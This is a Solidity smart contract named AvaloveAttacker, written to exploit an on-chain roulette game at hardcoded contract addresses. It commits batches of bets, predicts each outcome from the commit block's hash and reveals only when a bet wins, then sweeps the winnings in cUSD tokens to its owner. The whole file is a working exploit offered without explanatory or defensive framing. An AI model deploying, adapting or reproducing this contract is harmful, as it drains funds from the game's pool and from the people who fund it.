// SPDX-License-Identifier: MIT
pragma solidity ^0.8.24;

interface IERC20A {
    function balanceOf(address) external view returns (uint256);
    function approve(address, uint256) external returns (bool);
    function transfer(address, uint256) external returns (bool);
}
interface IRouletteA {
    function commitMultiBet(uint8[] calldata betTypes, uint8[] calldata numbers, uint256[] calldata amounts) external returns (uint256[] memory betIds);
    function revealMultiBet(uint256[] calldata betIds) external returns (uint8 result);
    function poolBalance() external view returns (uint256);
}

contract AvaloveAttacker {
    IERC20A public constant cUSD = IERC20A(0xBbdE1692Bce2D1D2e02DdDD8AeCebD21D1CaEF9C);
    IRouletteA public constant game = IRouletteA(0x98B2973f55E1a47BF9722C71aC0E8C24FDa1844F);
    address public immutable owner;

    uint256 public lastCommitBlock;
    uint256 public lastStake;
    uint256 private _idsCount;
    uint256[10] public ids;
    bool public lastHit;
    uint256 public attempts;
    uint256 public hits;
    uint256 public totalStaked;
    uint256 public totalPayout;

    constructor() {
        owner = msg.sender;
        cUSD.approve(address(game), type(uint256).max);
    }

    function attack() external {
        attempts++;
        uint256 pool = game.poolBalance();
        uint256 stake = pool / 3500;
        require(stake >= 1_000_000, "stake too small");
        lastStake = stake;
        totalStaked += stake * 10;
        uint8[] memory bt = new uint8[](10);
        uint8[] memory nums = new uint8[](10);
        uint256[] memory amts = new uint256[](10);
        for (uint256 i = 0; i < 10; i++) { bt[i] = 0; nums[i] = 1; amts[i] = stake; }
        uint256[] memory out = game.commitMultiBet(bt, nums, amts);
        for (uint256 i = 0; i < 10; i++) ids[i] = out[i];
        lastCommitBlock = block.number;
        lastHit = false;
    }

    function revealIfHit() external returns (bool) {
        uint256 cb = lastCommitBlock;
        require(cb != 0 && block.number > cb, "not ready");
        bytes32 h = blockhash(cb);
        require(h != bytes32(0), "zero hash");
        uint256 good = type(uint256).max;
        for (uint256 j = 0; j < 10; j++) {
            bytes32 seed = sha256(abi.encodePacked(h, address(this), lastStake, ids[j]));
            if (uint8(uint256(seed) % 37) == 1) { good = j; break; }
        }
        if (good == type(uint256).max) {
            lastHit = false;
            return false;
        }
        uint256[] memory order = new uint256[](10);
        order[0] = ids[good];
        uint256 k = 1;
        for (uint256 j = 0; j < 10; j++) {
            if (j != good) { order[k] = ids[j]; k++; }
        }
        uint8 r = game.revealMultiBet(order);
        require(r == 1, "result not 1");
        lastHit = true;
        hits++;
        uint256 perBet = (lastStake * 36 * 9000) / 10000; // 36x * 90% RTP
        totalPayout += perBet * 10;
        return true;
    }

    function sweep() external {
        require(msg.sender == owner, "owner");
        cUSD.transfer(owner, cUSD.balanceOf(address(this)));
    }

    function balance() external view returns (uint256) { return cUSD.balanceOf(address(this)); }
}
